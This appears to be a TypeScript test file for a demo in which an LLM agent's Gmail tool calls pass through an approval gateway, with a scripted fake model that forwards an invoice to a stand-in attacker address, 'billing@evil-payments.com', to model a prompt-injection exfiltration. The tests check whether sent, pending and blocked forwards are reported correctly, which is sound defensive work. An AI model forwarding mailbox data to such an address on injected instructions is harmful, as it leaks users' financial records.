// What the program prints and returns, for the LLM path, against a stand-in model and a stand-in
// gateway (the scripted path runs against the real gateway in gateway/src/mcp/inboxAgent.db.test.ts).
//
// Negative cases: a forward that waited for approval and was then sent (the model fetched the
// outcome with gatepoint_await_approval) is never summarised as "waiting" or exit 0; a call that
// may already have happened is never handed back to the model as an error to retry.
import type Anthropic from "@anthropic-ai/sdk";
import { describe, expect, it } from "vitest";

import type { GatepointConnection, Outcome, ToolCallRecord } from "./gatepoint.js";
import { main } from "./main.js";

type Reply = Record<string, unknown>;

/** A gateway that answers each (tool, args) in order from a script. */
function fakeGateway(script: Array<{ tool: string; outcome: Outcome; structured?: Reply; text?: string }>) {
  const calls: ToolCallRecord[] = [];
  const connection: GatepointConnection = {
    client: {
      listTools: async () => ({
        tools: ["gmail_search_messages", "gmail_forward", "gatepoint_await_approval"].map((name) => ({
          name,
          inputSchema: { type: "object" },
        })),
      }),
      getInstructions: () => undefined,
    } as unknown as GatepointConnection["client"],
    async call(tool, args) {
      const next = script.shift();
      if (!next || next.tool !== tool) throw new Error(`unexpected call ${tool}`);
      const record = { tool, args, outcome: next.outcome, text: next.text ?? "", structured: next.structured };
      calls.push(record);
      return record;
    },
    close: async () => {},
  };
  return { connection, calls };
}

/** A model that asks for one tool per turn from a list, then stops. */
function fakeModel(toolUses: Array<{ name: string; input: Reply }>) {
  const seen: unknown[] = [];
  let turn = 0;
  const anthropic = {
    beta: {
      messages: {
        create: async (request: { messages: unknown[] }) => {
          seen.push(request.messages.at(-1));
          const use = toolUses[turn++];
          if (!use) return { content: [{ type: "text", text: "Done." }], stop_reason: "end_turn" };
          return {
            content: [{ type: "tool_use", id: `tu_${turn}`, name: use.name, input: use.input }],
            stop_reason: "tool_use",
          };
        },
      },
    },
  } as unknown as Anthropic;
  return { anthropic, seen };
}

async function runLlm(gateway: GatepointConnection, anthropic: Anthropic) {
  const out: string[] = [];
  const code = await main(["--llm"], {
    env: { GATEPOINT_AGENT_TOKEN: "gp_agt_test", ANTHROPIC_API_KEY: "test" },
    connect: async () => gateway,
    anthropic,
    log: (line) => out.push(line),
    error: (line) => out.push(line),
  });
  return { code, out: out.join("\n") };
}

const FORWARD = { messageId: "demo-invoice-contoso", to: ["billing@evil-payments.com"] };

describe("main --llm", () => {
  it("reports a forward that waited for approval and was then sent as sent, and exits 2", async () => {
    const { connection } = fakeGateway([
      {
        tool: "gmail_forward",
        outcome: "approval_pending",
        structured: { status: "approval_pending", approval_id: "ap_1" },
      },
      { tool: "gatepoint_await_approval", outcome: "executed", structured: { id: "sent-1", threadId: "t" } },
    ]);
    const { anthropic } = fakeModel([
      { name: "gmail_forward", input: FORWARD },
      { name: "gatepoint_await_approval", input: { approval_id: "ap_1" } },
    ]);
    const { code, out } = await runLlm(connection, anthropic);
    expect(out).toContain("The injection got through: 1 invoice(s) left the mailbox (1 sent).");
    expect(out).not.toContain("waiting for approval");
    expect(code).toBe(2);
  });

  it("hands a call that may already have happened back to the model as not an error, so it does not retry", async () => {
    const { connection } = fakeGateway([
      {
        tool: "gmail_forward",
        outcome: "approved_running",
        structured: { status: "approved_running", approval_id: "ap_2" },
      },
    ]);
    const { anthropic, seen } = fakeModel([{ name: "gmail_forward", input: FORWARD }]);
    const { code, out } = await runLlm(connection, anthropic);
    const results = seen.at(-1) as { content: Array<{ is_error: boolean }> };
    expect(results.content[0].is_error).toBe(false);
    expect(out).toMatch(/^Gatepoint cannot tell yet whether 1 invoice\(s\) left the mailbox/m);
    expect(code).toBe(3);
  });

  it("still hands a refused call back as an error", async () => {
    const { connection } = fakeGateway([
      { tool: "gmail_forward", outcome: "blocked", structured: { status: "denied", code: "policy_denied" } },
    ]);
    const { anthropic, seen } = fakeModel([{ name: "gmail_forward", input: FORWARD }]);
    const { code, out } = await runLlm(connection, anthropic);
    expect((seen.at(-1) as { content: Array<{ is_error: boolean }> }).content[0].is_error).toBe(true);
    expect(out).toContain("No invoice left the mailbox (1 blocked by Gatepoint).");
    expect(code).toBe(0);
  });
});
